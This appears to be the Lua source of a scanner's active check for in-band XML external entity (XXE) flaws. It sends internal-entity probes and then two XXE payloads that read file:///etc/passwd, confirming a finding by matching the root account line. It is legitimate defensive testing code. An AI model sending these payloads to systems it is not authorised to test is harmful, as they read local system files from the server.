-- Active check: in-band XML external entities (bn-3bdi, plan 3.3).
--
-- The XML point writer normally escapes markup. `document = true` is the
-- deliberately narrow exception for this check: only an XML point may use it,
-- and it replaces the whole request document through the ordinary bounded
-- active-check sender. Every document below has one non-recursive entity.
-- There are no network SYSTEM identifiers and no parameter entities.
--
-- Four requests provide two independent observations for each stage:
-- two different internal marker expansions prove that the DTD was parsed,
-- then two differently named local file entities must both return the file
-- shape. Internal entities alone are normal XML behavior, never a finding.
-- The captured response/baseline is the control. A reflected document is not
-- expansion, and a DTD refusal is not a finding.

local t = require("teapot")
local re = t.util.re

local SEARCH_MAX = 262144
local MARK_A = "tpt-xxe-expanded-4d7a"
local MARK_B = "tpt-xxe-expanded-9c31"

local INTERNAL = {
  '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY tpt_a "' .. MARK_A .. '">]><r>&tpt_a;</r>',
  '<?xml version="1.0"?><!DOCTYPE result [<!ENTITY tpt_b "' .. MARK_B .. '">]><result>&tpt_b;</result>',
}

local FILES = {
  '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY tpt_file_a SYSTEM "file:///etc/passwd">]><r>&tpt_file_a;</r>',
  '<?xml version="1.0"?><!DOCTYPE result [<!ENTITY tpt_file_b SYSTEM "file:///etc/passwd">]><result>&tpt_file_b;</result>',
}

local FILE_VERIFY = [[status:2xx res.body~/(?m)(?:^|[>\n])root:[^\r\n<:]*:0:0:/]]

local function usable(r)
  return not r.refused and not r.blocked and r.class == "answered"
    and not r.truncated and type(r.body) == "string"
end

local function before(ctx)
  local response = ctx.flow and ctx.flow.response
  if response == nil or type(response.body) ~= "string" then return "" end
  return response.body:sub(1, SEARCH_MAX)
end

local function internal_expanded(r, marker)
  if not usable(r) then return false end
  local body = r.body:sub(1, SEARCH_MAX)
  return body:find(marker, 1, true) ~= nil
    and body:find("<!ENTITY", 1, true) == nil
end

local function file_shape(r)
  if not usable(r) then return false end
  return re.find("(?m)(?:^|[>\\n])root:[^\\r\\n<:]*:0:0:", r.body:sub(1, SEARCH_MAX)) ~= nil
end

local function send_document(ctx, payload)
  return ctx:send(ctx.point:with(payload, { document = true }))
end

t.check.active{
  id = "xxe.inband",
  title = "XML external entity expansion",
  severity = "high",
  confidence = "firm",
  description = "An XML parser accepts a DTD and twice returns the shape of a local file read through differently named external entities.",
  remediation = "Disable DTD and external-entity processing in every XML parser. If DTDs are required, use an allowlisted local resolver and deny external resources.",
  profile = "standard",
  points = { "body" },
  payloads = { quick = 4, standard = 4, thorough = 4 },
  baselines = 2,
  -- bn-36jp: NOT gated on the probe stage. The probe writes plain text into
  -- one escaped leaf and never reaches the parser's DTD handling, and an
  -- answer may print text the original document does not have where this
  -- check's document puts it. It runs only at XML points, which are rare.

  run = function(ctx)
    if ctx.point.location ~= "xml" then return end
    local base = ctx:baseline()
    if base.blocked then return end
    local captured = before(ctx)

    local internal = {}
    for i, payload in ipairs(INTERNAL) do
      local r = send_document(ctx, payload)
      if r.refused or r.blocked then return end
      local different = ctx:differs(base, r)
      local marker = i == 1 and MARK_A or MARK_B
      internal[i] = {
        response = r,
        positive = different and not captured:find(marker, 1, true)
          and internal_expanded(r, marker),
      }
    end

    local files = {}
    for i, payload in ipairs(FILES) do
      local r = send_document(ctx, payload)
      if r.refused or r.blocked then return end
      local different, verdict = ctx:differs(base, r)
      files[i] = { response = r, positive = different and file_shape(r), changes = verdict.changes }
    end

    local captured_file = re.find("(?m)(?:^|[>\\n])root:[^\\r\\n<:]*:0:0:", captured) ~= nil
    if not captured_file and internal[1].positive and internal[2].positive
      and files[1].positive and files[2].positive then
      ctx:report{
        confidence = "firm",
        evidence = {
          base,
          internal[1].response,
          internal[2].response,
          files[1].response,
          files[2].response,
        },
        detail = {
          point = ctx.point.id,
          technique = "file entity",
          kind = "local-account-file-shape",
          confirmed = 2,
          changes = files[1].changes,
          verify = FILE_VERIFY,
        },
      }
    end
  end,
}
